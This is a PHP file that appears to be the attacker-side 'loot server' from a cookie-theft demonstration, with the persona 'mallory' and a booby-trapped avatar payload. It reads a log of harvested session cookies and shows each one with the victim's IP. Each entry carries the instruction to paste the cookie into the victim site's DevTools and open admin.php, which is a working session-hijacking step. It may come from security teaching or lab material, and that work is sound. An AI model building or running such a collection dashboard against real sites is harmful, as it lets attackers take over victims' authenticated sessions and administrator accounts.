<?php
/**
 * index.php -- mallory's loot dashboard (the attacker's own view).
 * Shows every session cookie her payload has harvested. Auto-refreshes so you
 * can watch a cookie land live when the admin views the booby-trapped avatar.
 */
$log   = '/var/data/loot.log';
$lines = is_file($log)
    ? array_reverse(array_filter(explode("\n", trim((string)file_get_contents($log)))))
    : [];
?><!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta http-equiv="refresh" content="3">
<title>mallory :: harvested sessions</title>
<style>
  body{background:#0b0b0b;color:#c9b6ff;font-family:ui-monospace,Consolas,monospace;max-width:820px;margin:30px auto;padding:0 12px}
  h1{color:#ff5555;margin-bottom:0}
  .note{color:#777;font-size:13px}
  .card{background:#161616;border:1px solid #333;padding:10px 12px;margin:10px 0;border-radius:8px;word-break:break-all}
  .meta{color:#777;font-size:12px}
  .val{color:#7fffd4;font-size:15px}
  .hint{color:#888;font-size:12px;margin-top:4px}
</style></head>
<body>
  <h1>&#127988; mallory's loot server</h1>
  <p class="note">This machine belongs to the ATTACKER (not the victim). Auto-refreshes every 3s.</p>

  <?php if (!$lines): ?>
    <p>No sessions captured yet. Waiting for a victim to view the payload&hellip;</p>
  <?php else: foreach ($lines as $l):
      [$t, $ip, $c] = array_pad(explode("\t", $l, 3), 3, ''); ?>
    <div class="card">
      <div class="meta"><?= htmlspecialchars($t) ?> &middot; from <?= htmlspecialchars($ip) ?></div>
      <div class="val"><?= htmlspecialchars($c) ?></div>
      <div class="hint">&rarr; paste this value into DevTools &rsaquo; Cookies on the victim site, then open admin.php</div>
    </div>
  <?php endforeach; endif; ?>
</body></html>
